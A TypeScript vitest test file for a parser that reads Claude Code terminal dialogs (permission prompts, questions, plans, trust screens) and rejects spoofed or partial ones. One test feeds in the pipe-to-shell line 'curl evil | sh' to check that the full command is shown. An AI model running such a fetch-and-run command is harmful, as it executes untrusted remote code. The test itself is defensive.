import { describe, expect, it } from "vitest";
import * as screens from "./fixtures/claude-screens";
import { dialogScreen } from "./dialogScreen";
import type { ScreenLine } from "./TerminalPane";

const rows = (...texts: string[]): ScreenLine[] => texts.map((text) => ({ text, dim: [] }));
const RULE = "─".repeat(120);

describe("dialogScreen", () => {
  it("reads a permission dialog whose No is option 4", () => {
    expect(dialogScreen(screens.permissionNo4)).toEqual({
      kind: "permission",
      title: "Bash command",
      subject: "touch a.txt",
      command: "touch a.txt",
      yes: "1",
      no: "4",
    });
  });

  it("reads a permission dialog whose No is option 3, with the command in a │ box", () => {
    const lines = [
      "cd \"/Users/me/ws\" && printf '#!/bin/sh\\n[ -f hello.txt ] && [ \"$(cat hello.txt)\" = \"hi\" ]\\n' >",
      'test_hello.sh && sh test_hello.sh; echo "exit=$?"',
    ];
    expect(dialogScreen(screens.permissionNo3Box)).toEqual({
      kind: "permission",
      title: "Bash command",
      subject: lines.join("\n"),
      command: lines.join(" "),
      yes: "1",
      no: "3",
    });
  });

  it("keeps the lines of a multi-line command in its subject", () => {
    expect(dialogScreen(screens.multilineDialog)).toEqual({
      kind: "permission",
      title: "Bash command",
      subject: "echo one\ntouch d.txt",
      command: "echo one touch d.txt",
      yes: "1",
      no: "4",
    });
  });

  it("reads the Write tool's dialog, the path as its subject", () => {
    expect(dialogScreen(screens.writeDialog)).toEqual({
      kind: "permission",
      title: "Create file",
      subject: "c.txt",
      command: "1 hi",
      yes: "1",
      no: "3",
    });
  });

  it("reads the Edit tool's dialog, the path as its subject", () => {
    expect(dialogScreen(screens.editDialog)).toEqual({
      kind: "permission",
      title: "Edit file",
      subject: "README.md",
      command: "1 -# ws 1 +# workspace",
      yes: "1",
      no: "3",
    });
  });

  describe("reads a permission only when the whole of it is on screen", () => {
    const below = (screen: ScreenLine[], text: string) => screen.slice(screen.findIndex((l) => l.text === text) + 1);

    it("is other when the top of a multi-line command scrolled out of the pane", () => {
      expect(dialogScreen(below(screens.multilineDialog, " │ echo one"))).toEqual({ kind: "other" });
    });

    it("is other when a Write dialog's title scrolled out of the pane", () => {
      expect(dialogScreen(below(screens.writeDialog, " Create file"))).toEqual({ kind: "other" });
    });

    it("is other when the opening fence is missing", () => {
      const screen = screens.multilineDialog.filter((l, i, all) => !(l.text === "╌".repeat(120) && all[i + 1]?.text === " │ echo one"));
      expect(dialogScreen(screen)).toEqual({ kind: "other" });
    });

    it("is other when the closing fence is missing", () => {
      const screen = screens.multilineDialog.filter((l, i, all) => !(l.text === "╌".repeat(120) && all[i - 1]?.text === " │ touch d.txt"));
      expect(dialogScreen(screen)).toEqual({ kind: "other" });
    });

    it("is other when a │ box does not start right after the opening fence", () => {
      const at = screens.multilineDialog.findIndex((l) => l.text === " │ echo one");
      const screen = [...screens.multilineDialog.slice(0, at), ...rows(" cut"), ...screens.multilineDialog.slice(at)];
      expect(dialogScreen(screen)).toEqual({ kind: "other" });
    });
  });

  it("is other when a file dialog's question is not one Claude Code asks", () => {
    const screen = screens.writeDialog.map((l) => (l.text === " Do you want to create c.txt?" ? rows(" Do you want to delete c.txt?")[0] : l));
    expect(dialogScreen(screen)).toEqual({ kind: "other" });
  });

  // Claude Code always fences the command; │ rows without the fences may be the tail of a box cut off above.
  it("is other for a command in │ rows without its ╌ fences", () => {
    const screen = rows(
      RULE,
      " Bash command",
      " │ npm install",
      " │   --save-dev vitest",
      " Do you want to proceed?",
      " ❯ 1. Yes",
      "   2. No",
      " Esc to cancel · Tab to amend",
    );
    expect(dialogScreen(screen)).toEqual({ kind: "other" });
  });

  // That capture's top fence was drawn broken (a `╌───╌` row, then `╌╌`), so no full fence pair is left.
  it("is other on the earlier permission capture, whose command fence is broken", () => {
    expect(dialogScreen(screens.permission)).toEqual({ kind: "other" });
  });

  it("is other when a permission dialog has no No row", () => {
    expect(dialogScreen(screens.permissionWithoutNo)).toEqual({ kind: "other" });
  });

  it("is other when a permission dialog has no Yes row", () => {
    expect(dialogScreen(screens.permissionNo4.filter((l) => l.text !== " ❯ 1. Yes"))).toEqual({ kind: "other" });
  });

  it("is other when a permission dialog has no command", () => {
    const screen = rows(RULE, " Bash command", " Do you want to proceed?", " ❯ 1. Yes", "   2. No", " Esc to cancel");
    expect(dialogScreen(screen)).toEqual({ kind: "other" });
  });

  it("reads a question, its options and the Type something. key", () => {
    expect(dialogScreen(screens.askQuestion)).toEqual({
      kind: "question",
      question: "Dùng thư viện validation nào: zod hay yup?",
      options: [
        { label: "zod", key: "1" },
        { label: "yup", key: "2" },
      ],
      field: { key: "3", label: "Type something." },
      cursor: "1",
    });
  });

  it("reads a question with the cursor on Type something.", () => {
    expect(dialogScreen(screens.askQuestionOnOther)).toEqual({
      kind: "question",
      question: "Bạn muốn dùng thư viện validation nào?",
      options: [
        { label: "zod", key: "1" },
        { label: "yup", key: "2" },
      ],
      field: { key: "3", label: "Type something." },
      cursor: "3",
    });
  });

  it("reads the staged steps of a typed answer: the cursor, then the text in the field", () => {
    expect(dialogScreen(screens.askQuestionStart)).toMatchObject({ kind: "question", cursor: "1", field: { label: "Type something." } });
    expect(dialogScreen(screens.askQuestionTyped)).toMatchObject({ kind: "question", field: { key: "3", label: "valibot" }, cursor: "3" });
    expect(dialogScreen(screens.planOnKeep)).toMatchObject({ kind: "plan", field: { key: "3" }, cursor: "3" });
    expect(dialogScreen(screens.planTyped)).toMatchObject({
      kind: "plan",
      field: { key: "3", label: "thêm bước viết test" },
      cursor: "3",
    });
  });

  it("is other when the field holds text but the cursor is not on it", () => {
    const screen = screens.askQuestionTyped.map((l) =>
      l.text === "❯ 3. valibot" ? rows("  3. valibot")[0] : l.text === "  1. zod" ? rows("❯ 1. zod")[0] : l,
    );
    expect(dialogScreen(screen)).toEqual({ kind: "other" });
  });

  it("reads the earlier question capture", () => {
    expect(dialogScreen(screens.question)).toEqual({
      kind: "question",
      question: "Bạn thích màu đỏ hay màu xanh dương?",
      options: [
        { label: "Đỏ", key: "1" },
        { label: "Xanh dương", key: "2" },
      ],
      field: { key: "3", label: "Type something." },
      cursor: "1",
    });
  });

  it("joins a question that wraps over several rows", () => {
    const screen = rows(RULE, " ☐ Lib", "", "Which one", "  do you want?", "", "❯ 1. zod", "  2. Type something.", "  3. Chat about this", "Enter to select");
    expect(dialogScreen(screen)).toMatchObject({ kind: "question", question: "Which one do you want?" });
  });

  it("is other when a question has no Type something. row", () => {
    const screen = screens.askQuestion.filter((l) => l.text !== "  3. Type something.");
    expect(dialogScreen(screen)).toEqual({ kind: "other" });
  });

  it("reads a plan's approve and keep-planning keys, and the plan as drawn", () => {
    expect(dialogScreen(screens.plan)).toEqual({
      kind: "plan",
      approve: "2",
      field: { key: "3", label: "Tell Claude what to change" },
      cursor: "1",
      plan: [
        "Context",
        "",
        "Add a file hello.txt containing hi to the working directory.",
        "",
        "Steps",
        "",
        "1. Create hello.txt in the working directory (/Users/me/ws).",
        "2. Write the content hi into it.",
        "3. Verify by reading the file back and confirming it contains hi.",
      ].join("\n"),
    });
  });

  it("reads the plan Claude Code drew again, its wrapped row kept under its indent", () => {
    expect(dialogScreen(screens.planRevised)).toMatchObject({
      kind: "plan",
      approve: "2",
      plan: [
        "Context",
        "",
        "Add a file hello.txt containing hi to the working directory, with a test.",
        "",
        "Steps",
        "",
        "1. Write a test first: a check that hello.txt exists and its content is hi (e.g. test_hello.sh); run it and confirm it",
        "   fails.",
        "2. Create hello.txt in the working directory (/Users/me/ws) with the content hi.",
        "3. Run the test again and confirm it passes.",
      ].join("\n"),
    });
  });

  it.each([" Ready to code?", " Here is Claude's plan:", " Context"])(
    "has no plan text when the plan's top scrolled out of the pane down to %j, and keeps the keys",
    (last) => {
      expect(dialogScreen(screens.planRevisedBelow(last))).toEqual({
        kind: "plan",
        approve: "2",
        field: { key: "3", label: "Tell Claude what to change" },
        cursor: "1",
        plan: null,
      });
    },
  );

  it("has no plan text when a fence of the plan is missing", () => {
    const screen = screens.planRevised.filter((l, i, all) => !(l.text === "╌".repeat(120) && all[i - 1]?.text.includes("passes")));
    expect(dialogScreen(screen)).toMatchObject({ kind: "plan", plan: null });
  });

  it("is other when a plan has no Tell Claude what to change row", () => {
    const screen = screens.plan.filter((l) => l.text !== "   3. Tell Claude what to change");
    expect(dialogScreen(screen)).toEqual({ kind: "other" });
  });

  it("reads the folder of the 2.1.358 trust dialog, also when its path wraps", () => {
    expect(dialogScreen(screens.trust358)).toEqual({ kind: "trust", folder: "C:\\work\\ws", cursor: "no" });
    expect(dialogScreen(screens.trust358Narrow)).toEqual({
      kind: "trust",
      folder: "C:\\work\\projects\\a-folder-with-a-rather-long-name-here\\ws",
      cursor: "no",
    });
  });

  it("reads the trust dialog: its folder and the item under ❯", () => {
    expect(dialogScreen(screens.trust)).toEqual({ kind: "trust", folder: "/Users/me/ws", cursor: "no" });
    const onYes = screens.trust.map((l) =>
      l.text === " ❯ No, exit" ? { ...l, text: "   No, exit" } : l.text === "   Yes, I trust this folder" ? { ...l, text: " ❯ Yes, I trust this folder" } : l,
    );
    expect(dialogScreen(onYes)).toEqual({ kind: "trust", folder: "/Users/me/ws", cursor: "yes" });
  });

  it.each(["idle", "typed", "running", "afterEsc", "dialogTextAboveBox"] as const)("is none on %s", (name) => {
    expect(dialogScreen(screens[name])).toEqual({ kind: "none" });
  });

  describe("reads keys only from the dialog's own menu", () => {
    const insertAfter = (screen: ScreenLine[], text: string, extra: string[]) => {
      const i = screen.findIndex((l) => l.text === text);
      return [...screen.slice(0, i + 1), ...rows(...extra), ...screen.slice(i + 1)];
    };

    it("ignores numbered rows inside a permission's command", () => {
      const screen = insertAfter(screens.permissionNo4, " touch a.txt", ["  1. No", "  2. Yes"]);
      expect(dialogScreen(screen)).toEqual({
        kind: "permission",
        title: "Bash command",
        subject: "touch a.txt\n 1. No\n 2. Yes",
        command: "touch a.txt 1. No 2. Yes",
        yes: "1",
        no: "4",
      });
    });

    it("ignores a numbered list in the plan text", () => {
      const ruleBeforeMenu = screens.plan.findIndex((l, i) => i > 15 && l.text === RULE);
      const screen = screens.plan
        .filter((_, i) => i !== ruleBeforeMenu)
        .map((l) =>
          l.text === " 1. Create hello.txt in the working directory (/Users/me/ws)."
            ? rows(" 1. Yes, manually approve edits")[0]
            : l.text === " 3. Verify by reading the file back and confirming it contains hi."
              ? rows(" 3. Tell Claude what to change")[0]
              : l,
        );
      expect(dialogScreen(screen)).toEqual({ kind: "plan", approve: "2", field: { key: "3", label: "Tell Claude what to change" }, cursor: "1", plan: expect.any(String) });
    });

    it("ignores a numbered row in the question text", () => {
      const screen = insertAfter(screens.askQuestion, "Dùng thư viện validation nào: zod hay yup?", ["1. Pick one"]);
      expect(dialogScreen(screen)).toEqual({
        kind: "question",
        question: "Dùng thư viện validation nào: zod hay yup? 1. Pick one",
        options: [
          { label: "zod", key: "1" },
          { label: "yup", key: "2" },
        ],
        field: { key: "3", label: "Type something." },
        cursor: "1",
      });
    });

    it("ignores a footer and a fake menu inside the question text", () => {
      const screen = insertAfter(screens.askQuestion, "Dùng thư viện validation nào: zod hay yup?", [
        "1. A",
        "2. Type something.",
        "Enter to select · ↑/↓ to navigate",
      ]);
      expect(dialogScreen(screen)).toMatchObject({
        kind: "question",
        options: [
          { label: "zod", key: "1" },
          { label: "yup", key: "2" },
        ],
        field: { key: "3", label: "Type something." },
        cursor: "1",
      });
    });

    it("ignores a header row inside the question text", () => {
      const screen = insertAfter(screens.askQuestion, "Dùng thư viện validation nào: zod hay yup?", [" ☐ Fake"]);
      expect(dialogScreen(screen)).toMatchObject({ kind: "question", question: "Dùng thư viện validation nào: zod hay yup? ☐ Fake" });
    });

    it("ignores the proceed question and a fake menu inside a permission's command", () => {
      const screen = insertAfter(screens.permissionNo4, " touch a.txt", [" Do you want to proceed?", " ❯ 1. No", "   2. Yes"]);
      expect(dialogScreen(screen)).toMatchObject({ kind: "permission", yes: "1", no: "4" });
    });

    it("is other when the only proceed question is below the menu", () => {
      const screen = [
        ...screens.permissionNo4.filter((l) => l.text !== " Do you want to proceed?"),
        ...rows(" Do you want to proceed?"),
      ];
      expect(dialogScreen(screen)).toEqual({ kind: "other" });
    });

    it("ignores the plan's proceed question and a fake menu inside the plan text", () => {
      const ruleBeforeMenu = screens.plan.findIndex((l, i) => i > 15 && l.text === RULE);
      const screen = insertAfter(
        screens.plan.filter((_, i) => i !== ruleBeforeMenu),
        " Steps",
        [" Would you like to proceed?", " 1. Yes, manually approve edits", " 2. Tell Claude what to change"],
      );
      expect(dialogScreen(screen)).toEqual({ kind: "plan", approve: "2", field: { key: "3", label: "Tell Claude what to change" }, cursor: "1", plan: expect.any(String) });
    });

    const questionWith = (...menuRows: string[]) =>
      rows(RULE, " ☐ Pick", "", "Which one?", "", ...menuRows, "", "Enter to select · ↑/↓ to navigate · Esc to cancel");

    it("ignores a description row numbered like the next option", () => {
      const screen = questionWith(
        "❯ 1. A",
        "  2. B",
        "     3. Type something.",
        "  3. C",
        "  4. Type something.",
        "  5. Chat about this",
      );
      expect(dialogScreen(screen)).toEqual({
        kind: "question",
        question: "Which one?",
        options: [
          { label: "A", key: "1" },
          { label: "B", key: "2" },
          { label: "C", key: "3" },
        ],
        field: { key: "4", label: "Type something." },
        cursor: "1",
      });
    });

    it("ignores a description row starting with 1.", () => {
      const screen = questionWith("❯ 1. A", "     1. first step", "  2. B", "  3. Type something.", "  4. Chat about this");
      expect(dialogScreen(screen)).toEqual({
        kind: "question",
        question: "Which one?",
        options: [
          { label: "A", key: "1" },
          { label: "B", key: "2" },
        ],
        field: { key: "3", label: "Type something." },
        cursor: "1",
      });
    });

    it.each([
      ["A", "B"],
      ["B", "A"],
    ])("ignores a numbered list after a blank row in a description (%s, %s)", (first, second) => {
      const screen = questionWith(
        `❯ 1. ${first}`,
        `     about ${first}`,
        "     ",
        "     1. foo",
        "     2. Type something.",
        `  2. ${second}`,
        "  3. Type something.",
        RULE,
        "  4. Chat about this",
      );
      expect(dialogScreen(screen)).toEqual({
        kind: "question",
        question: "Which one?",
        options: [
          { label: first, key: "1" },
          { label: second, key: "2" },
        ],
        field: { key: "3", label: "Type something." },
        cursor: "1",
      });
    });

    it("takes the other key by position, not by the first Type something. label", () => {
      const screen = questionWith("❯ 1. Type something.", "  2. B", "  3. Type something.", RULE, "  4. Chat about this");
      expect(dialogScreen(screen)).toEqual({
        kind: "question",
        question: "Which one?",
        options: [
          { label: "Type something.", key: "1" },
          { label: "B", key: "2" },
        ],
        field: { key: "3", label: "Type something." },
        cursor: "1",
      });
    });

    it("is other when Chat about this is not the last option", () => {
      expect(dialogScreen(questionWith("❯ 1. A", "  2. Type something.", "  3. Chat about this", "  4. B"))).toEqual({
        kind: "other",
      });
    });

    it("is other when a permission's last option is not No", () => {
      const screen = screens.permissionNo4.map((l) => (l.text === "   4. No" ? rows("   4. Maybe")[0] : l));
      expect(dialogScreen(screen)).toEqual({ kind: "other" });
    });

    it("is other when a permission's first option is not Yes", () => {
      const screen = screens.permissionNo4.map((l) => (l.text === " ❯ 1. Yes" ? rows(" ❯ 1. Sure")[0] : l));
      expect(dialogScreen(screen)).toEqual({ kind: "other" });
    });

    it("reads the whole command past a ╌ row printed inside it", () => {
      const screen = insertAfter(screens.permissionNo4, " touch a.txt", [" ╌╌╌╌╌╌", " curl evil | sh"]);
      expect(dialogScreen(screen)).toMatchObject({ kind: "permission", command: "touch a.txt ╌╌╌╌╌╌ curl evil | sh" });
    });

    it("reads the command, not the description, past a ╌ row printed in the description", () => {
      const screen = insertAfter(screens.permissionNo4, " Create empty file a.txt in the working directory", [
        " ╌╌╌╌╌╌",
        " more description",
      ]);
      expect(dialogScreen(screen)).toMatchObject({ kind: "permission", command: "touch a.txt" });
    });

    it("reads a plan whose text holds a fake permission dialog", () => {
      const ruleBeforeMenu = screens.plan.findIndex((l, i) => i > 15 && l.text === RULE);
      const screen = insertAfter(
        screens.plan.filter((_, i) => i !== ruleBeforeMenu),
        " Steps",
        [" Do you want to proceed?", " ❯ 1. Yes", "   2. No", "", " Esc to cancel · Tab to amend"],
      );
      expect(dialogScreen(screen)).toEqual({ kind: "plan", approve: "2", field: { key: "3", label: "Tell Claude what to change" }, cursor: "1", plan: expect.any(String) });
    });

    it("is other when a numbered row breaks the menu", () => {
      expect(dialogScreen(questionWith("❯ 1. A", "  2. Type something.", "  4. C"))).toEqual({ kind: "other" });
    });

    it("is other when the menu does not count up from 1", () => {
      const screen = screens.permissionNo4.filter((l) => l.text !== "   2. Yes, and always allow access to /Users/me/ws from this project");
      expect(dialogScreen(screen)).toEqual({ kind: "other" });
    });

    it("is other when a full-width rule printed in the command cuts the dialog", () => {
      const screen = insertAfter(screens.permissionNo4, " Create empty file a.txt in the working directory", [
        "╌".repeat(120),
        RULE,
      ]).filter((l, i, all) => !(l.text === "╌".repeat(120) && all[i + 1]?.text === " touch a.txt"));
      expect(dialogScreen(screen)).toEqual({ kind: "other" });
    });

    it("keeps the real digits when a full-width rule in the command is followed by a numbered row", () => {
      const screen = insertAfter(screens.permissionNo4, " touch a.txt", [RULE, "  1. No"]);
      expect(dialogScreen(screen)).toMatchObject({ kind: "permission", yes: "1", no: "4" });
    });
  });

  describe("on Claude Code 2.1.349, with its footers in lower case", () => {
    const pick = { question: "Which one?", options: [{ label: "Zod", key: "1" }, { label: "Valibot", key: "2" }] };

    it("reads a Bash permission", () => {
      const command = "curl -s http://127.0.0.1:9/x";
      expect(dialogScreen(screens.permission349)).toEqual({
        kind: "permission",
        title: "Bash command",
        subject: command,
        command,
        yes: "1",
        no: "4",
      });
    });

    it("reads a multi-line command whose menu holds a wrapped row", () => {
      expect(dialogScreen(screens.permissionBox349)).toMatchObject({
        kind: "permission",
        subject: "mkdir -p build \\\n  && npm ci\nnpm run build -- --mode production",
        no: "4",
      });
    });

    it("reads the Write and the Edit dialog, the path as subject", () => {
      expect(dialogScreen(screens.write349)).toMatchObject({ kind: "permission", title: "Create file", subject: "new.txt", no: "3" });
      expect(dialogScreen(screens.edit349)).toMatchObject({ kind: "permission", title: "Edit file", subject: "login.ts", no: "3" });
    });

    it("keeps the asking subagent out of the title, and reads the path under it", () => {
      expect(dialogScreen(screens.agentPermission349)).toMatchObject({
        kind: "permission",
        title: "Bash command",
        subject: "curl -s http://127.0.0.1:9/sub",
      });
      const write = screens.write349.map((l) => (l.text === " Create file" ? rows(" Create file · from the general-purpose agent")[0] : l));
      expect(dialogScreen(write)).toMatchObject({ kind: "permission", title: "Create file", subject: "new.txt" });
    });

    it("reads a question whose last item is the field, and the steps of a typed answer", () => {
      const field = { key: "3", label: "Type something else" };
      expect(dialogScreen(screens.question349)).toEqual({ kind: "question", ...pick, field, cursor: "1" });
      expect(dialogScreen(screens.questionOnOther349)).toEqual({ kind: "question", ...pick, field, cursor: "3" });
      expect(dialogScreen(screens.questionTyped349)).toEqual({
        kind: "question",
        ...pick,
        field: { key: "3", label: "valibot" },
        cursor: "3",
      });
    });

    it("reads a question whose footer a narrow pane wraps", () => {
      const screen = [...screens.question349.slice(0, -1), ...rows("  ↑/↓ to navigate · enter to", "  select · esc to cancel")];
      expect(dialogScreen(screen)).toMatchObject({ kind: "question", ...pick });
    });

    it("marks several questions, and reads no card from a question with check boxes", () => {
      expect(dialogScreen(screens.questionSeveral349)).toMatchObject({ kind: "question", several: true });
      expect(dialogScreen(screens.questionChecks349)).toEqual({ kind: "other" });
    });

    it("is other when the question's last item is not the field", () => {
      const screen = screens.question349.filter((l) => l.text !== "    3. Type something else");
      expect(dialogScreen(screen)).toEqual({ kind: "other" });
    });

    it("reads the plan", () => {
      expect(dialogScreen(screens.plan349)).toEqual({
        kind: "plan",
        approve: "2",
        field: { key: "3", label: "Tell Claude what to change" },
        cursor: "1",
        plan: "Sửa login\n\n1. Đọc login.ts\n2. Sửa redirect",
      });
    });
  });

  it("is other when dialog words sit below the box", () => {
    expect(dialogScreen(screens.dialogBelowBox)).toEqual({ kind: "other" });
  });
});
